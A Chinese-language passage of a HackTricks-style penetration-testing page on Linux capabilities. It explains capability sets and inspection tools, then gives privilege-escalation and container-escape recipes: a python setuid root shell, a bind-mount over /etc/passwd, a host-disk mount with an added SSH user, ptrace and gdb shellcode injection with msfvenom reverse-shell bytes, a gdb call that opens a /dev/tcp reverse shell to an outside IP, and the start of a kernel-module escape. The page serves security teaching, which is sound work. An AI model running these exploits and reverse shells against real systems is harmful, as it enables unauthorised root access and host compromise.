# <span class="translation-source-anchor" id="linux-capabilities"></span>Linux 能力

{{#include ../../banners/hacktricks-training.md}}

Linux 能力将**root 权限拆分为更小且彼此独立的单元**，使进程能够仅拥有部分权限。这样可以避免不必要地授予完整的 root 权限，从而降低风险。<sup>[[3]](#references)[[4]](#references)[[5]](#references)[[14]](#references)</sup>

### <span class="translation-source-anchor" id="the-problem"></span>问题：

- 普通用户的权限有限，例如无法执行打开原始套接字或绑定 1024 以下 Internet 端口等操作；能力机制可以只授予所需操作的权限，而不必授予完整的 root 权限。<sup>[[14]](#references)</sup>

### <span class="translation-source-anchor" id="capability-sets"></span>能力集合：

Linux 会为每个线程提供这些能力集合；当进程更改凭据或执行文件时，内核会应用相应的限制。<sup>[[14]](#references)</sup>

1. **可继承（CapInh）**：

   - **用途**：当执行的文件具有相匹配的文件可继承能力时，标识哪些能力可在 `execve()` 后加入许可集合。
   - **功能**：线程的可继承集合会在 `execve()` 期间保留；仅有这些能力本身并不会使其生效。
   - **限制**：向此集合添加能力受许可集合和边界集合的约束。<sup>[[14]](#references)</sup>

2. **有效（CapEff）**：

   - **用途**：表示进程当前实际使用的能力。
   - **功能**：内核会检查此能力集合，以决定是否授予执行各种操作的权限。对于文件，此集合可以是一个标志，用于指示是否将文件的许可能力视为有效。
   - **重要性**：有效集合对于即时权限检查至关重要，它是进程可用的活动能力集合。

3. **许可（CapPrm）**：

   - **用途**：定义进程可拥有的最大能力集合。
   - **功能**：进程可以将许可集合中的能力提升到有效集合，从而获得使用该能力的权限。进程也可以从许可集合中丢弃能力。
   - **界限**：如果某项能力从此集合中被移除，通常无法恢复，除非执行授予该能力的文件，或发生其他特权转换。<sup>[[14]](#references)</sup>

4. **边界（CapBnd）**：

   - **用途**：限制进程在 `execve()` 期间从文件获取的能力，以及可添加到可继承集合中的能力。
   - **功能**：此集合会在 `fork()` 后继承，并在 `execve()` 后保留；调用者具有 `CAP_SETPCAP` 时，可以从中移除能力。
   - **使用场景**：从此集合中移除不必要的能力，可以限制后续获取特权。<sup>[[14]](#references)</sup>

5. **环境（CapAmb）**：
   - **用途**：允许选定的能力在对非特权程序执行 `execve()` 后继续保留在许可集合和有效集合中。
   - **功能**：当执行的文件不具特权时，环境能力会添加到新的许可集和有效集。
   - **限制**：能力只有同时存在于许可集和可继承集中时，才能成为环境能力；执行 set-user-ID/set-group-ID 文件或带有能力的文件时，环境能力集会被清空。<sup>[[8]](#references)[[9]](#references)[[14]](#references)</sup>

## <span class="translation-source-anchor" id="processes--binaries-capabilities"></span>进程与二进制文件的能力

### <span class="translation-source-anchor" id="processes-capabilities"></span>进程能力

若要查看特定进程的能力，请使用 /proc 目录中的 **status** 文件。由于其中提供了更多详细信息，我们只关注与 Linux 能力相关的信息。\
请注意，对于所有正在运行的进程，能力信息都是按线程维护的；而文件能力则存储在 `security.capability` 扩展属性中。<sup>[[14]](#references)[[15]](#references)</sup>

你可以在 /usr/include/linux/capability.h 中找到已定义的能力。

你可以通过 `cat /proc/self/status` 或使用 `capsh --print` 查看当前进程的能力，也可以查看其他进程的能力`/proc/<pid>/status`。<sup>[[15]](#references)[[26]](#references)</sup>

```bash
cat /proc/1234/status | grep Cap
cat /proc/$$/status | grep Cap #This will print the capabilities of the current process
```

在大多数系统上，该命令应返回五行能力信息。<sup>[[15]](#references)</sup>

- CapInh = 可继承能力
- CapPrm = 许可能力
- CapEff = 有效能力
- CapBnd = 边界集
- CapAmb = 环境能力集

```bash
#These are the typical capabilities of a root owned process (all)
CapInh: 0000000000000000
CapPrm: 0000003fffffffff
CapEff: 0000003fffffffff
CapBnd: 0000003fffffffff
CapAmb: 0000000000000000
```

这些十六进制数字难以理解。我们可以使用 `capsh` 工具将其解码为能力名称。<sup>[[26]](#references)</sup>

```bash
capsh --decode=0000003fffffffff
0x0000003fffffffff=cap_chown,cap_dac_override,cap_dac_read_search,cap_fowner,cap_fsetid,cap_kill,cap_setgid,cap_setuid,cap_setpcap,cap_linux_immutable,cap_net_bind_service,cap_net_broadcast,cap_net_admin,cap_net_raw,cap_ipc_lock,cap_ipc_owner,cap_sys_module,cap_sys_rawio,cap_sys_chroot,cap_sys_ptrace,cap_sys_pacct,cap_sys_admin,cap_sys_boot,cap_sys_nice,cap_sys_resource,cap_sys_time,cap_sys_tty_config,cap_mknod,cap_lease,cap_audit_write,cap_audit_control,cap_setfcap,cap_mac_override,cap_mac_admin,cap_syslog,cap_wake_alarm,cap_block_suspend,37
```

现在来检查 `ping` 使用的**能力**：

```bash
cat /proc/9491/status | grep Cap
CapInh:    0000000000000000
CapPrm:    0000000000003000
CapEff:    0000000000000000
CapBnd:    0000003fffffffff
CapAmb:    0000000000000000

capsh --decode=0000000000003000
0x0000000000003000=cap_net_admin,cap_net_raw
```

虽然这种方法可行，但还有一种更简单的方法。若要查看正在运行的进程的能力，请使用 **getpcaps** 工具，并在后面指定进程 ID（PID）；该工具也接受进程 ID 列表。<sup>[[22]](#references)</sup>

```bash
getpcaps 1234
```

在为 `tcpdump` 二进制文件授予 `cap_net_admin` 和 `cap_net_raw` 以便嗅探网络后，来检查它的能力（`tcpdump` 正在进程 9562 中运行）。<sup>[[22]](#references)[[25]](#references)</sup>

```bash
#The following command give tcpdump the needed capabilities to sniff traffic
$ setcap cap_net_raw,cap_net_admin=eip /usr/sbin/tcpdump

$ getpcaps 9562
Capabilities for `9562': = cap_net_admin,cap_net_raw+ep

$ cat /proc/9562/status | grep Cap
CapInh:    0000000000000000
CapPrm:    0000000000003000
CapEff:    0000000000003000
CapBnd:    0000003fffffffff
CapAmb:    0000000000000000

$ capsh --decode=0000000000003000
0x0000000000003000=cap_net_admin,cap_net_raw
```

如你所见，能力信息与通过两种方式检查进程所得的结果一致。`getpcaps` 工具使用 libcap 查询目标进程的能力，并以文本形式输出；它接受一个或多个 PID。<sup>[[22]](#references)</sup>

### <span class="translation-source-anchor" id="binaries-capabilities"></span>二进制文件能力

二进制文件可以具有在执行期间应用的文件能力。例如，`ping` 二进制文件可能带有 `cap_net_raw` 能力。<sup>[[14]](#references)</sup>

```bash
getcap /usr/bin/ping
/usr/bin/ping = cap_net_raw+ep
```

你可以使用 `getcap -r` **搜索具有能力的二进制文件**。<sup>[[23]](#references)</sup>

```bash
getcap -r / 2>/dev/null
```

### <span class="translation-source-anchor" id="dropping-capabilities-with-capsh"></span>使用 capsh 丢弃能力

如果我们从当前的边界集合中移除 `CAP_NET_RAW`，需要此能力的程序就不能再使用它了。<sup>[[26]](#references)</sup>

```bash
capsh --drop=cap_net_raw --print -- -c "tcpdump"
```

除了 _capsh_ 本身的输出之外，_tcpdump_ 命令本身也应该会报错。

> /bin/bash: /usr/sbin/tcpdump: 操作不允许

此错误表明，从边界集合中移除 `CAP_NET_RAW` 后，`tcpdump` 无法凭借所请求的文件能力执行。

### <span class="translation-source-anchor" id="remove-capabilities"></span>移除能力

你可以使用 `setcap -r` 移除文件的能力。<sup>[[25]](#references)</sup>

```bash
setcap -r </path/to/binary>
```

## <span class="translation-source-anchor" id="user-capabilities"></span>用户能力

Linux 不会将文件能力直接分配给登录用户， 但 `pam_cap` PAM 模块可以使用 `/etc/security/capability.conf` 为经过身份验证的会话设置可继承能力。<sup>[[16]](#references)</sup>每条配置都会将以逗号分隔的能力名称或编号映射到 一个或多个用户名。<sup>[[17]](#references)</sup>
文件示例：

```bash
# Simple
cap_sys_ptrace               developer
cap_net_raw                  user1

# Multiple capablities
cap_net_admin,cap_net_raw    jrnetadmin
# Identical, but with numeric values
12,13                        jrnetadmin

# Combining names and numerics
cap_sys_admin,22,25          jrsysadmin
```

## <span class="translation-source-anchor" id="environment-capabilities"></span>环境能力

编译以下程序后，即可**在提供能力的环境中启动一个 bash shell**。<sup>[[14]](#references)</sup>

```c:ambient.c
/*
 * Test program for the ambient capabilities
 *
 * compile using:
 * gcc -Wl,--no-as-needed -lcap-ng -o ambient ambient.c
 * Set effective, inherited and permitted capabilities to the compiled binary
 * sudo setcap cap_setpcap,cap_net_raw,cap_net_admin,cap_sys_nice+eip ambient
 *
 * To get a shell with additional caps that can be inherited do:
 *
 * ./ambient /bin/bash
 */

#include <stdlib.h>
#include <stdio.h>
#include <string.h>
#include <errno.h>
#include <sys/prctl.h>
#include <linux/capability.h>
#include <cap-ng.h>

static void set_ambient_cap(int cap) {
  int rc;
  capng_get_caps_process();
  rc = capng_update(CAPNG_ADD, CAPNG_INHERITABLE, cap);
  if (rc) {
    printf("Cannot add inheritable cap\n");
    exit(2);
  }
  capng_apply(CAPNG_SELECT_CAPS);
  /* Note the two 0s at the end. Kernel checks for these */
  if (prctl(PR_CAP_AMBIENT, PR_CAP_AMBIENT_RAISE, cap, 0, 0)) {
    perror("Cannot set cap");
    exit(1);
  }
}
void usage(const char * me) {
  printf("Usage: %s [-c caps] new-program new-args\n", me);
  exit(1);
}
int default_caplist[] = {
  CAP_NET_RAW,
  CAP_NET_ADMIN,
  CAP_SYS_NICE,
  -1
};
int * get_caplist(const char * arg) {
  int i = 1;
  int * list = NULL;
  char * dup = strdup(arg), * tok;
  for (tok = strtok(dup, ","); tok; tok = strtok(NULL, ",")) {
    list = realloc(list, (i + 1) * sizeof(int));
    if (!list) {
      perror("out of memory");
      exit(1);
    }
    list[i - 1] = atoi(tok);
    list[i] = -1;
    i++;
  }
  return list;
}
int main(int argc, char ** argv) {
  int rc, i, gotcaps = 0;
  int * caplist = NULL;
  int index = 1; // argv index for cmd to start
  if (argc < 2)
    usage(argv[0]);
  if (strcmp(argv[1], "-c") == 0) {
    if (argc <= 3) {
      usage(argv[0]);
    }
    caplist = get_caplist(argv[2]);
    index = 3;
  }
  if (!caplist) {
    caplist = (int * ) default_caplist;
  }
  for (i = 0; caplist[i] != -1; i++) {
    printf("adding %d to ambient list\n", caplist[i]);
    set_ambient_cap(caplist[i]);
  }
  printf("Ambient forking shell\n");
  if (execv(argv[index], argv + index))
    perror("Cannot exec");
  return 0;
}
```

```bash
gcc -Wl,--no-as-needed -lcap-ng -o ambient ambient.c
sudo setcap cap_setpcap,cap_net_raw,cap_net_admin,cap_sys_nice+eip ambient
./ambient /bin/bash
```

在**由已编译的环境二进制文件执行的 bash shell**中，可以看到**新增的能力**（普通用户在“当前”部分不会拥有任何能力）。<sup>[[14]](#references)</sup>

```bash
capsh --print
Current: = cap_net_admin,cap_net_raw,cap_sys_nice+eip
```

> [!CAUTION]
> 你**只能添加同时存在于**许可集和可继承集中的能力。<sup>[[14]](#references)</sup>

### <span class="translation-source-anchor" id="capability-awarecapability-dumb-binaries"></span>能力感知型／能力无感知型二进制文件

能力无感知型二进制文件是指设置了文件能力、但不使用 libcap 管理这些能力的程序。如果设置了文件有效位，内核就会将文件的许可能力启用到进程的有效集合中；如果进程未获得所有许可能力，执行就可能失败。<sup>[[14]](#references)</sup>

## <span class="translation-source-anchor" id="service-capabilities"></span>服务能力

以 root 身份运行的系统服务可能会保留广泛的能力，除非其执行环境对这些能力加以限制。在 systemd 单元中，`User=`用于选择服务用户，而 `AmbientCapabilities=`则会将指定能力添加到被执行进程的环境能力集合中。<sup>[[18]](#references)</sup>

```bash
[Service]
User=bob
AmbientCapabilities=CAP_NET_BIND_SERVICE
```

## <span class="translation-source-anchor" id="capabilities-in-docker-containers"></span>Docker 容器中的能力

Docker 启动容器时会赋予一组默认能力，可以通过 `--cap-add` 和 `--cap-drop` 修改；可以使用 `amicontained` 检查容器示例。<sup>[[19]](#references)[[24]](#references)</sup>

```bash
docker run --rm -it  r.j3ss.co/amicontained bash
Capabilities:
	BOUNDING -> chown dac_override fowner fsetid kill setgid setuid setpcap net_bind_service net_raw sys_chroot mknod audit_write setfcap

# Add a capabilities
docker run --rm -it --cap-add=SYS_ADMIN r.j3ss.co/amicontained bash

# Add all capabilities
docker run --rm -it --cap-add=ALL r.j3ss.co/amicontained bash

# Remove all and add only one
docker run --rm -it  --cap-drop=ALL --cap-add=SYS_PTRACE r.j3ss.co/amicontained bash
```

## <span class="translation-source-anchor" id="privesccontainer-escape"></span>权限提升／容器逃逸

执行特权操作后，**如果你想限制自己的进程**（例如设置 chroot 并绑定套接字后），能力会很有用。不过，也可以通过向进程传递恶意命令或参数来利用这些能力，而这些命令或参数随后会以 root 身份运行。<sup>[[2]](#references)</sup>

你可以使用 `setcap` 强制为程序设置文件能力，并使用 `getcap` 查询这些能力。<sup>[[23]](#references)[[25]](#references)</sup>

```bash
#Set Capability
setcap cap_net_raw+ep /sbin/ping

#Get Capability
getcap /sbin/ping
/sbin/ping = cap_net_raw+ep
```

对于文件能力文本，`+ep`会将指定能力添加到有效集和许可集；`-`则会降低所选标志。<sup>[[21]](#references)</sup>

要查找系统或文件夹中具有能力的程序，请使用 `getcap -r`。<sup>[[23]](#references)</sup>

```bash
getcap -r / 2>/dev/null
```

### <span class="translation-source-anchor" id="exploitation-example"></span>利用示例

在以下示例中，发现二进制文件 `/usr/bin/python2.6` 存在提权漏洞：

```bash
setcap cap_setuid+ep /usr/bin/python2.7
/usr/bin/python2.7 = cap_setuid+ep

#Exploit
/usr/bin/python2.7 -c 'import os; os.setuid(0); os.system("/bin/bash");'
```

允许 **任何用户嗅探数据包**所需的 `tcpdump`**能力**：

```bash
setcap cap_net_raw,cap_net_admin=eip /usr/sbin/tcpdump
getcap /usr/sbin/tcpdump
/usr/sbin/tcpdump = cap_net_admin,cap_net_raw+eip
```

### <span class="translation-source-anchor" id="the-special-case-of-an-omitted-capability-name"></span>省略能力名称的特殊情况

在 libcap 的文本格式中，`getcap myelf` 报告 `myelf =ep`，表示**所有能力**都被标记为有效且许可，但仍受执行进程的能力边界集、用户命名空间及其他执行限制约束。空文件能力集表示为 `myelf =`（没有 `e` 或 `p`）；它不同于不带能力属性的文件。`=ep` 文件本身不会将进程 UID 更改为 root，但能够使用 `CAP_DAC_READ_SEARCH` 或 `CAP_DAC_OVERRIDE` 的程序可能读取其 Unix UID 原本无权读取的文件。在将其输入选项视为特权文件读取途径之前，请确认实际可执行文件的文件模式、命名空间和有效能力。参见 libcap 的[能力文本格式](https://man7.org/linux/man-pages/man7/cap_text_formats.7.html)和[空值行为](https://man7.org/linux/man-pages/man8/getcap.8.html)。<sup>[[14]](#references)</sup>

## CAP_SYS_ADMIN

**[`CAP_SYS_ADMIN`](https://man7.org/linux/man-pages/man7/capabilities.7.html)** 是一种效力极强的 Linux 能力，因其广泛的**管理权限**（例如挂载设备或操纵内核功能），通常被视为接近 root 级别的能力。虽然对于模拟整个系统的容器而言不可或缺，但 **`CAP_SYS_ADMIN` 会带来重大的安全挑战**，尤其是在容器化环境中，因为它可能导致权限提升和系统遭到破坏。因此，使用它时应进行严格的安全评估并谨慎管理， 并强烈建议在特定应用的容器中移除此能力，以遵循**最小权限原则**并缩小攻击面。<sup>[[14]](#references)</sup>

对于命名空间切换，作用范围至关重要：`setns()` 会针对拥有目标命名空间的用户命名空间检查 `CAP_SYS_ADMIN`。进入挂载命名空间还要求调用者的用户命名空间中具有 `CAP_SYS_CHROOT`。因此，仅在私有重映射用户命名空间中持有的能力，并不能授予任意进入初始主机命名空间的权限。<sup>[[14]](#references)</sup>

**二进制文件示例**

```bash
getcap -r / 2>/dev/null
/usr/bin/python2.7 = cap_sys_admin+ep
```

使用 Python，你可以将修改后的 _passwd_ 文件挂载到真实的 _passwd_ 文件之上：

```bash
cp /etc/passwd ./ #Create a copy of the passwd file
openssl passwd -1 -salt abc password #Get hash of "password"
vim ./passwd #Change roots passwords of the fake passwd file
```

最后，将修改后的 `passwd` 文件**挂载**到 `/etc/passwd` 上：

```python
from ctypes import *
libc = CDLL("libc.so.6")
libc.mount.argtypes = (c_char_p, c_char_p, c_char_p, c_ulong, c_char_p)
MS_BIND = 4096
source = b"/path/to/fake/passwd"
target = b"/etc/passwd"
filesystemtype = b"none"
options = b"rw"
mountflags = MS_BIND
libc.mount(source, target, filesystemtype, mountflags, options)
```

这样，你就可以使用密码“password”以 root 身份执行 **`su`**。

**环境示例（Docker 容器逃逸）**

你可以使用以下命令检查 Docker 容器中已启用的能力：

```
capsh --print
Current: = cap_chown,cap_dac_override,cap_dac_read_search,cap_fowner,cap_fsetid,cap_kill,cap_setgid,cap_setuid,cap_setpcap,cap_linux_immutable,cap_net_bind_service,cap_net_broadcast,cap_net_admin,cap_net_raw,cap_ipc_lock,cap_ipc_owner,cap_sys_module,cap_sys_rawio,cap_sys_chroot,cap_sys_ptrace,cap_sys_pacct,cap_sys_admin,cap_sys_boot,cap_sys_nice,cap_sys_resource,cap_sys_time,cap_sys_tty_config,cap_mknod,cap_lease,cap_audit_write,cap_audit_control,cap_setfcap,cap_mac_override,cap_mac_admin,cap_syslog,cap_wake_alarm,cap_block_suspend,cap_audit_read+ep
Bounding set =cap_chown,cap_dac_override,cap_dac_read_search,cap_fowner,cap_fsetid,cap_kill,cap_setgid,cap_setuid,cap_setpcap,cap_linux_immutable,cap_net_bind_service,cap_net_broadcast,cap_net_admin,cap_net_raw,cap_ipc_lock,cap_ipc_owner,cap_sys_module,cap_sys_rawio,cap_sys_chroot,cap_sys_ptrace,cap_sys_pacct,cap_sys_admin,cap_sys_boot,cap_sys_nice,cap_sys_resource,cap_sys_time,cap_sys_tty_config,cap_mknod,cap_lease,cap_audit_write,cap_audit_control,cap_setfcap,cap_mac_override,cap_mac_admin,cap_syslog,cap_wake_alarm,cap_block_suspend,cap_audit_read
Securebits: 00/0x0/1'b0
 secure-noroot: no (unlocked)
 secure-no-suid-fixup: no (unlocked)
 secure-keep-caps: no (unlocked)
uid=0(root)
gid=0(root)
groups=0(root)
```

在前面的输出中可以看到，SYS_ADMIN 能力已启用。<sup>[[14]](#references)</sup>

- **挂载**

具备适当的设备和命名空间访问权限后，这可以让 Docker 容器**挂载主机磁盘并访问其内容**。设备节点必须对应真实的主机设备，设备 cgroup 必须允许访问该设备，并且挂载基于块设备的文件系统需要在初始用户命名空间中具备 `CAP_SYS_ADMIN`。<sup>[[14]](#references)</sup>

```bash
lsblk -o NAME,PATH,TYPE,SIZE,FSTYPE,MOUNTPOINTS
node_root_device=/dev/sda1 # Replace with the validated filesystem partition or LV.
mkdir -p /mnt/host
mount -o ro "${node_root_device}" /mnt/host
cat /mnt/host/etc/hostname
umount /mnt/host
```

- **完全访问**

在前一种方法中，我们成功访问了主机磁盘。\
如果主机运行着 **ssh** 服务器，你可以**在已挂载的磁盘中创建一个用户**，并通过 SSH 访问它。<sup>[[14]](#references)</sup>

```bash
#Like in the example before, the first step is to mount the docker host disk
node_root_device=/dev/sda1
mount "${node_root_device}" /mnt/host

#Then, search for open ports inside the docker host
nc -v -n -w2 -z 172.17.0.1 1-65535
(UNKNOWN) [172.17.0.1] 2222 (?) open

#Finally, create a new user inside the docker host and use it to access via SSH
chroot /mnt/host adduser john
ssh john@172.17.0.1 -p 2222
```

直接读写 `/mnt/host` 下的内容，本身就意味着可以访问主机文件系统。最后的 `chroot` 只是为了方便使用路径，此外还需要 `CAP_SYS_CHROOT`；它并不是造成逃逸的步骤。

## CAP_SYS_PTRACE

具备 `CAP_SYS_PTRACE` 后，进程可以跟踪和检查其 PID 命名空间中可见的其他进程。若要从 Docker 容器中针对主机进程操作，请与主机共享 PID 命名空间，即使用 `--pid=host`（或加入包含目标进程的命名空间）。<sup>[[14]](#references)[[20]](#references)</sup>

**[`CAP_SYS_PTRACE`](https://man7.org/linux/man-pages/man7/capabilities.7.html)** 允许使用 `ptrace(2)` 提供的调试和系统调用跟踪功能，以及 `process_vm_readv(2)` 和 `process_vm_writev(2)` 等跨进程内存访问调用。虽然 `CAP_SYS_PTRACE` 对诊断和监控很有用，但如果启用后没有采取限制措施（例如对 `ptrace(2)` 使用 seccomp 过滤器），就可能严重削弱系统安全性。具体来说，它可能被利用来绕过其他安全限制，尤其是 seccomp 施加的限制，[例如这个概念验证（PoC）](https://gist.github.com/thejh/8346f47e359adecd1d53)就展示了这一点。<sup>[[10]](#references)</sup>

**二进制示例（python）**

```bash
getcap -r / 2>/dev/null
/usr/bin/python2.7 = cap_sys_ptrace+ep
```

```python
import ctypes
import sys
import struct
# Macros defined in <sys/ptrace.h>
# https://code.woboq.org/qt5/include/sys/ptrace.h.html
PTRACE_POKETEXT = 4
PTRACE_GETREGS = 12
PTRACE_SETREGS = 13
PTRACE_ATTACH = 16
PTRACE_DETACH = 17
# Structure defined in <sys/user.h>
# https://code.woboq.org/qt5/include/sys/user.h.html#user_regs_struct
class user_regs_struct(ctypes.Structure):
    _fields_ = [
        ("r15", ctypes.c_ulonglong),
        ("r14", ctypes.c_ulonglong),
        ("r13", ctypes.c_ulonglong),
        ("r12", ctypes.c_ulonglong),
        ("rbp", ctypes.c_ulonglong),
        ("rbx", ctypes.c_ulonglong),
        ("r11", ctypes.c_ulonglong),
        ("r10", ctypes.c_ulonglong),
        ("r9", ctypes.c_ulonglong),
        ("r8", ctypes.c_ulonglong),
        ("rax", ctypes.c_ulonglong),
        ("rcx", ctypes.c_ulonglong),
        ("rdx", ctypes.c_ulonglong),
        ("rsi", ctypes.c_ulonglong),
        ("rdi", ctypes.c_ulonglong),
        ("orig_rax", ctypes.c_ulonglong),
        ("rip", ctypes.c_ulonglong),
        ("cs", ctypes.c_ulonglong),
        ("eflags", ctypes.c_ulonglong),
        ("rsp", ctypes.c_ulonglong),
        ("ss", ctypes.c_ulonglong),
        ("fs_base", ctypes.c_ulonglong),
        ("gs_base", ctypes.c_ulonglong),
        ("ds", ctypes.c_ulonglong),
        ("es", ctypes.c_ulonglong),
        ("fs", ctypes.c_ulonglong),
        ("gs", ctypes.c_ulonglong),
    ]

libc = ctypes.CDLL("libc.so.6")

pid=int(sys.argv[1])

# Define argument type and respone type.
libc.ptrace.argtypes = [ctypes.c_uint64, ctypes.c_uint64, ctypes.c_void_p, ctypes.c_void_p]
libc.ptrace.restype = ctypes.c_uint64

# Attach to the process
libc.ptrace(PTRACE_ATTACH, pid, None, None)
registers=user_regs_struct()

# Retrieve the value stored in registers
libc.ptrace(PTRACE_GETREGS, pid, None, ctypes.byref(registers))
print("Instruction Pointer: " + hex(registers.rip))
print("Injecting Shellcode at: " + hex(registers.rip))

# Shell code copied from exploit db. https://github.com/0x00pf/0x00sec_code/blob/master/mem_inject/infect.c
shellcode = "\x48\x31\xc0\x48\x31\xd2\x48\x31\xf6\xff\xc6\x6a\x29\x58\x6a\x02\x5f\x0f\x05\x48\x97\x6a\x02\x66\xc7\x44\x24\x02\x15\xe0\x54\x5e\x52\x6a\x31\x58\x6a\x10\x5a\x0f\x05\x5e\x6a\x32\x58\x0f\x05\x6a\x2b\x58\x0f\x05\x48\x97\x6a\x03\x5e\xff\xce\xb0\x21\x0f\x05\x75\xf8\xf7\xe6\x52\x48\xbb\x2f\x62\x69\x6e\x2f\x2f\x73\x68\x53\x48\x8d\x3c\x24\xb0\x3b\x0f\x05"

# Inject the shellcode into the running process byte by byte.
for i in xrange(0,len(shellcode),4):
    # Convert the byte to little endian.
    shellcode_byte_int=int(shellcode[i:4+i].encode('hex'),16)
    shellcode_byte_little_endian=struct.pack("<I", shellcode_byte_int).rstrip('\x00').encode('hex')
    shellcode_byte=int(shellcode_byte_little_endian,16)

    # Inject the byte.
    libc.ptrace(PTRACE_POKETEXT, pid, ctypes.c_void_p(registers.rip+i),shellcode_byte)

print("Shellcode Injected!!")

# Modify the instuction pointer
registers.rip=registers.rip+2

# Set the registers
libc.ptrace(PTRACE_SETREGS, pid, None, ctypes.byref(registers))
print("Final Instruction Pointer: " + hex(registers.rip))

# Detach from the process.
libc.ptrace(PTRACE_DETACH, pid, None, None)
```

**二进制示例（gdb）**

具备 `ptrace` 能力的 `gdb`：

```
/usr/bin/gdb = cap_sys_ptrace+ep
```

调试器上的能力只能作为审查线索。请检查当前进程是否能执行该确切文件（包括组权限和 ACL 权限），以及执行后 `CAP_SYS_PTRACE` 是否有效， 并检查同一 PID 命名空间中是否有可见且可附加的高权限目标进程。`no_new_privs`、`nosuid` 挂载、能力边界集、Yama、seccomp 或 LSM 都可能改变结果。请参阅 [`capabilities(7)`](https://man7.org/linux/man-pages/man7/capabilities.7.html) 和[内核的 Yama 文档](https://docs.kernel.org/admin-guide/LSM/Yama.html)。枚举文件和进程元数据，但不附加到目标进程。

使用 msfvenom 创建 shellcode，以便通过 gdb 注入内存

```python
# msfvenom -p linux/x64/shell_reverse_tcp LHOST=10.10.14.11 LPORT=9001 -f py -o revshell.py
buf =  b""
buf += b"\x6a\x29\x58\x99\x6a\x02\x5f\x6a\x01\x5e\x0f\x05"
buf += b"\x48\x97\x48\xb9\x02\x00\x23\x29\x0a\x0a\x0e\x0b"
buf += b"\x51\x48\x89\xe6\x6a\x10\x5a\x6a\x2a\x58\x0f\x05"
buf += b"\x6a\x03\x5e\x48\xff\xce\x6a\x21\x58\x0f\x05\x75"
buf += b"\xf6\x6a\x3b\x58\x99\x48\xbb\x2f\x62\x69\x6e\x2f"
buf += b"\x73\x68\x00\x53\x48\x89\xe7\x52\x57\x48\x89\xe6"
buf += b"\x0f\x05"

# Divisible by 8
payload = b"\x90" * (-len(buf) % 8) + buf

# Change endianess and print gdb lines to load the shellcode in RIP directly
for i in range(0, len(buf), 8):
	chunk = payload[i:i+8][::-1]
	chunks = "0x"
	for byte in chunk:
		chunks += f"{byte:02x}"

	print(f"set {{long}}($rip+{i}) = {chunks}")
```

使用 gdb 调试 root 进程，并复制粘贴先前生成的 gdb 命令行：

```bash
# Let's write the commands to a file
echo 'set {long}($rip+0) = 0x296a909090909090
set {long}($rip+8) = 0x5e016a5f026a9958
set {long}($rip+16) = 0x0002b9489748050f
set {long}($rip+24) = 0x48510b0e0a0a2923
set {long}($rip+32) = 0x582a6a5a106ae689
set {long}($rip+40) = 0xceff485e036a050f
set {long}($rip+48) = 0x6af675050f58216a
set {long}($rip+56) = 0x69622fbb4899583b
set {long}($rip+64) = 0x8948530068732f6e
set {long}($rip+72) = 0x050fe689485752e7
c' > commands.gdb
# In this case there was a sleep run by root
## NOTE that the process you abuse will die after the shellcode
/usr/bin/gdb -p $(pgrep sleep)
[...]
(gdb) source commands.gdb
Continuing.
process 207009 is executing new program: /usr/bin/dash
[...]
```

**环境示例（Docker 逃逸）——另一种 gdb 滥用方式**

如果已安装 **GDB**（或者可以通过 `apk add gdb` 或 `apt install gdb` 等方式安装），你可以**调试一个可见的主机进程**，并让它调用 `system` 函数。这要求在目标的用户命名空间中有效具备 `CAP_SYS_PTRACE`，并且能看到主机 PID；**不**需要 `CAP_SYS_ADMIN`。不过，Yama、不可转储状态、seccomp 和 LSM 策略仍可能阻止附加。

```bash
gdb -p 1234
(gdb) call (void)system("ls")
(gdb) call (void)system("sleep 5")
(gdb) call (void)system("bash -c 'bash -i >& /dev/tcp/192.168.115.135/5656 0>&1'")
```

你将无法看到已执行命令的输出，但该进程会执行这条命令（因此可以获得反向 Shell）。

> [!WARNING]
> 如果出现错误“当前上下文中没有符号 ‘system’。”，请查看前面的示例，了解如何通过 gdb 在程序中加载 shellcode。

**环境示例（Docker 逃逸）- Shellcode 注入**

你可以使用以下命令检查 Docker 容器中启用的功能：

```bash
capsh --print
Current: = cap_chown,cap_dac_override,cap_fowner,cap_fsetid,cap_kill,cap_setgid,cap_setuid,cap_setpcap,cap_net_bind_service,cap_net_raw,cap_sys_chroot,cap_sys_ptrace,cap_mknod,cap_audit_write,cap_setfcap+ep
Bounding set =cap_chown,cap_dac_override,cap_fowner,cap_fsetid,cap_kill,cap_setgid,cap_setuid,cap_setpcap,cap_net_bind_service,cap_net_raw,cap_sys_chroot,cap_sys_ptrace,cap_mknod,cap_audit_write,cap_setfcap
Securebits: 00/0x0/1'b0
 secure-noroot: no (unlocked)
 secure-no-suid-fixup: no (unlocked)
 secure-keep-caps: no (unlocked)
uid=0(root)
gid=0(root)
groups=0(root
```

列出 **主机**上正在运行的**进程**：`ps -eaf`

1. 获取**架构**：`uname -m`
2. 查找适用于该架构的 **shellcode**（[https://www.exploit-db.com/exploits/41128](https://www.exploit-db.com/exploits/41128)）
3. 找到一个**程序**，将 **shellcode** **注入**进程内存（[https://github.com/0x00pf/0x00sec_code/blob/master/mem_inject/infect.c](https://github.com/0x00pf/0x00sec_code/blob/master/mem_inject/infect.c)）
4. 在程序中**修改** **shellcode**，然后**编译**：`gcc inject.c -o inject`
5. **注入**并获取你的 **Shell**：`./inject 299; nc 172.17.0.1 5600`

## CAP_SYS_MODULE

**[`CAP_SYS_MODULE`](https://man7.org/linux/man-pages/man7/capabilities.7.html)** 赋予进程**加载和卸载内核模块（系统调用 `init_module(2)`、`finit_module(2)` 和 `delete_module(2)`）** 的权限，使其能够直接访问内核的核心操作。此功能会带来严重的安全风险，因为加载模块可能会改变内核行为，并可能突破隔离边界。<sup>[[6]](#references)[[14]](#references)</sup>
在普通的、以 root 权限运行的 Linux 容器中， 它的目标是**共享的主机内核**，因此可直接导致逃逸。此功能必须在初始用户命名空间中生效，因为模块加载不受命名空间隔离。gVisor、Kata 或 Hyper-V 等用户空间内核或虚拟机隔离运行时，会改变可触及的内核边界。模块加载仍可能被 `modules_disabled`、内核锁定、签名强制验证、seccomp 或 LSM 阻止。<sup>[[14]](#references)</sup>

**二进制文件示例**

在以下示例中，二进制文件 **`python`** 具有此功能。

```bash
getcap -r / 2>/dev/null
/usr/bin/python2.7 = cap_sys_module+ep
```

默认情况下，**`modprobe`** 命令会在目录 **`/lib/modules/$(uname -r)`** 中查找依赖项列表和映射文件。\
要利用这一点，我们来创建一个伪造的 **lib/modules** 文件夹：

```bash
mkdir lib/modules -p
cp -a /lib/modules/5.0.0-20-generic/ lib/modules/$(uname -r)
```

然后**编译内核模块（下面有两个示例），并将其复制**到此文件夹：

```bash
cp reverse-shell.ko lib/modules/$(uname -r)/
```

